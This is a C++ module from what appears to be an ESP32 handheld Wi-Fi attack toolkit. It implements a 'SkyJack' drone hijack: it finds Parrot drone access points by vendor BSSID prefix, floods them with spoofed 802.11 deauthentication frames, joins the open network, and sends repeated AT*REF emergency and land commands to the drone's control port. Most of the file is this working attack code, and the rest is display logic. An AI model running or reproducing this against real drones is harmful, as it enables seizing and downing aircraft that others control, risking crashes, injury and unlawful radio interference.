#pragma once
// SkyJack - faithful port of V1 skyjackDroneMode(): scans channels 1-13 for a
// Parrot drone AP (BSSID prefix 90:03:B7 / 00:26:7E / A0:14:3D), deauths it,
// connects to its open AP, then sends the Parrot AT emergency + land commands.
// Pixel-faithful green status-log screen (V1 drawSkyjackStatus appended lines)
// and the V1 waitAndReturnToMenu centered splash + 1500ms auto-return.
// Device-agnostic (WiFiClient for the AT channel; raw deauth via esp_wifi).
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/theme.h"
#include "../../core/layout.h"
#include "../../core/wifi_raw.h"
#include "../../core/wifi_bands.h"   // dual-band scan/deauth: 5GHz Parrot drones (Bebop) on the C5 Mini

namespace evil {

class SkyJackModule : public Module {
 public:
  const char* name() const override { return "SkyJack"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 20; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    lines_ = 0; phase_ = SCAN; chan_ = 1;
    status(ctx, ">> SKYJACK MODE <<");         // V1 drawSkyjackStatus adds a 2nd ">> "
    WiFi.mode(WIFI_STA); WiFi.disconnect(true); delay(100);
    bands::ensureDualBand();   // C5 Mini: the per-channel scan below then also covers 5GHz channels
    status(ctx, ">> SKYJACK SCAN <<");
    return true;
  }

  Tick loop(Context& ctx) override {
    if (ctx.nav == Nav::BACK) return Tick::DONE;   // escape the (blocking) scan

    switch (phase_) {
      case SCAN: {
        status(ctx, (String("Scanning CH ") + chan_).c_str());
        // Deliberate V2 fix: per-channel 2000ms dwell. V1 scanned ALL channels
        // with a 1-13ms dwell (max_ms_per_chan=ch) and missed the drone.
        WiFi.scanNetworks(false, true, false, 2000, chan_);
        int n = WiFi.scanComplete();
        for (int i = 0; i < n; ++i) {
          String b = WiFi.BSSIDstr(i);
          if (b.startsWith("90:03:B7") || b.startsWith("00:26:7E") || b.startsWith("A0:14:3D")) {
            ssid_ = WiFi.SSID(i); bssid_ = b; droneChan_ = chan_;
            for (int k = 0; k < 6; ++k) sscanf(b.c_str() + k * 3, "%2hhx", &bm_[k]);
            break;   // V1 L30284: keep the FIRST matching Parrot BSSID, not the last
          }
        }
        WiFi.scanDelete();
        if (ssid_.length()) { phase_ = DEAUTH; }
        else {
          chan_ = bands::next((uint8_t)chan_);   // 2.4 1-13 then 5GHz on the C5 Mini; 2.4-only elsewhere
          if (chan_ == bands::kHop[0]) {          // wrapped back to the first channel = swept every band
            status(ctx, "No Parrot drones found.");
            splashReturn(ctx, "No Parrot drones.");
            return Tick::DONE;
          }
        }
        break;
      }
      case DEAUTH: {
        // V1 drone info: three separate lines.
        status(ctx, (String("Drone: ") + ssid_).c_str());
        status(ctx, (String("BSSID: ") + bssid_).c_str());
        status(ctx, (String("Channel: ") + droneChan_).c_str());
        status(ctx, "Sending deauth...");
        // V1: full stack re-init before injection (STA -> NULL mode), TX on AP iface.
        esp_wifi_set_promiscuous(false);
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_wifi_init(&cfg);
        esp_wifi_set_mode(WIFI_MODE_NULL);
        esp_wifi_start();
        bands::ensureDualBand();   // the full stack re-init above resets band mode -> re-enable 5GHz before tuning a 5GHz drone channel
        esp_wifi_set_channel(droneChan_, WIFI_SECOND_CHAN_NONE);
        delay(100);
        uint8_t pkt[26]; buildDeauth(pkt);
        for (int i = 0; i < 30; ++i) { esp_wifi_80211_tx(WIFI_IF_AP, pkt, 26, false); delay(10); }  // V1: AP iface, 30x delay(10)
        status(ctx, "Deauth sent.");
        delay(1000);
        phase_ = CONNECT; break;
      }
      case CONNECT: {
        // V1: WiFi.mode(STA) + begin() restores the station after the NULL-mode deauth.
        status(ctx, "Connecting...");
        WiFi.mode(WIFI_STA); WiFi.begin(ssid_.c_str());
        uint32_t t0 = millis(); bool ok = false;
        while (millis() - t0 < 6000) { if (WiFi.status() == WL_CONNECTED) { ok = true; break; } delay(500); }
        if (!ok) {
          status(ctx, "Connection failed.");
          splashReturn(ctx, "Fail connect.");
          return Tick::DONE;
        }
        status(ctx, "Connected!");
        status(ctx, "Sending EMERGENCY + LAND...");
        // Parrot AR.Drone AT*REF channel. V1 hardcodes the drone AP 192.168.1.1:5556.
        WiFiClient c;
        if (c.connect("192.168.1.1", 5556)) {
          // V1: 5x { EMERGENCY, LAND } on the AT*REF channel with an incrementing seq.
          // V1 L30197: atSeq is a GLOBAL initialized to 1, so it persists across
          // SkyJack runs and is NOT reset -- static mirrors that exactly.
          static uint32_t seq = 1;
          for (int i = 0; i < 5; ++i) {
            c.print("AT*REF=" + String(seq++) + ",290717952\r");  // emergency
            delay(50);
            c.print("AT*REF=" + String(seq++) + ",290717696\r");  // land
            delay(50);
          }
          c.stop();
          status(ctx, "Commands sent.");
        } else {
          status(ctx, "Drone not responding.");
        }
        delay(1000);
        WiFi.disconnect(true);
        splashReturn(ctx, "SkyJack done.");
        return Tick::DONE;
      }
      default: break;
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override { (void)ctx; WiFi.disconnect(true); radio().release(); }

 private:
  enum Phase { SCAN, DEAUTH, CONNECT };

  void buildDeauth(uint8_t* p) {
    // V1 buildDeauthPacket: FC C0 00, duration 3A 01, dst broadcast, src/bssid =
    // drone BSSID, seq 00 00, reason 00 00 (last 2 bytes zero-filled in V1).
    uint8_t f[26] = {0xC0, 0x00, 0x3A, 0x01, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
                     bm_[0], bm_[1], bm_[2], bm_[3], bm_[4], bm_[5],
                     bm_[0], bm_[1], bm_[2], bm_[3], bm_[4], bm_[5],
                     0x00, 0x00, 0x00, 0x00};
    memcpy(p, f, 26);
  }

  // V1 drawSkyjackStatus: green size-1 text, every line prefixed ">> ", start
  // Y=20, lineHeight=12, up to maxY=135. On overflow V1 does NOT page-wipe: it
  // hardware-scrolls the panel up one line (M5.Display.scroll(0,-lineHeight)),
  // backs the cursor up one line, clears the newly-exposed bottom strip, and
  // appends there -- a continuous scroll-up log. The Display facade now exposes
  // scroll(), so we reproduce V1 exactly.
  // V1 lineHeight 12, maxY 135 (= panel height); both now derived live from the screen.
  // Module title bar (V2 UI consistency: same bar as the Config RF screen). The log
  // body starts below y=15 and old lines scroll up UNDER the bar, so redrawing the bar
  // after every scroll keeps it pinned while the log scrolls behind it.
  void drawBar(Display& d) {
    d.fillRect(0, 0, d.width(), lay::px(d, 14), 0x0841);
    d.drawFastHLine(0, lay::px(d, 14), d.width(), color::Orange);
    d.setText(color::Orange, 0x0841, lay::body(d)); d.text(lay::px(d, 3), lay::px(d, 3), "SKYJACK");
  }
  void status(Context& ctx, const char* msg) {
    Display& d = ctx.display;
    const int lineH = lay::px(d, 12);                // V1 lineHeight 12
    if (lines_ == 0) { d.clear(color::Black); drawBar(d); cursorY_ = lay::px(d, 20); }  // V1 start Y=20, now under the bar
    if (cursorY_ + lineH > d.height()) {             // V1: next line would overflow (V1 maxY=135=panel height)
      d.scroll(0, -lineH);                           // shift panel up one line
      cursorY_ -= lineH;
      d.fillRect(0, cursorY_, d.width(), lineH, color::Black);  // clear new bottom line
      drawBar(d);                                    // repaint the bar the scroll dragged up
    }
    d.setText(color::Green, color::Black, lay::body(d));
    d.text(lay::px(d, 5), cursorY_, (String(">> ") + msg).c_str());
    d.flush();
    Serial.println("[SkyJack] " + String(msg));   // V1 L30221: mirror every line to USB serial
    cursorY_ += lineH; ++lines_;
  }

  // V1 waitAndReturnToMenu: clear, size 1.5, menuTextUnFocusedColor, center the
  // message (charWidth 10), show 1500ms, then auto-return to the menu with no
  // keypress. (In V2 the kernel services serial/DNS; returning Tick::DONE hands
  // control back to the menu.) The three SkyJack splash strings are all < 24
  // chars, so V1's word-wrap never splits them: a single centered line matches.
  void splashReturn(Context& ctx, const char* message) {
    Display& d = ctx.display;
    d.clear(color::Black);
    d.setText(theme().menuTextUnfoc, color::Black, lay::title(d));
    const int charWidth = lay::px(d, 10);
    int lineWidth = (int)strlen(message) * charWidth;
    int startX = (d.width() - lineWidth) / 2;
    int startY = (d.height() - lay::px(d, 12)) / 2;
    d.text(startX, startY, message);
    d.flush();
    delay(1500);
  }

  Phase  phase_ = SCAN;
  int    chan_ = 1, droneChan_ = 1, lines_ = 0, cursorY_ = 20;
  String ssid_, bssid_;
  uint8_t bm_[6]{};
};

}  // namespace evil
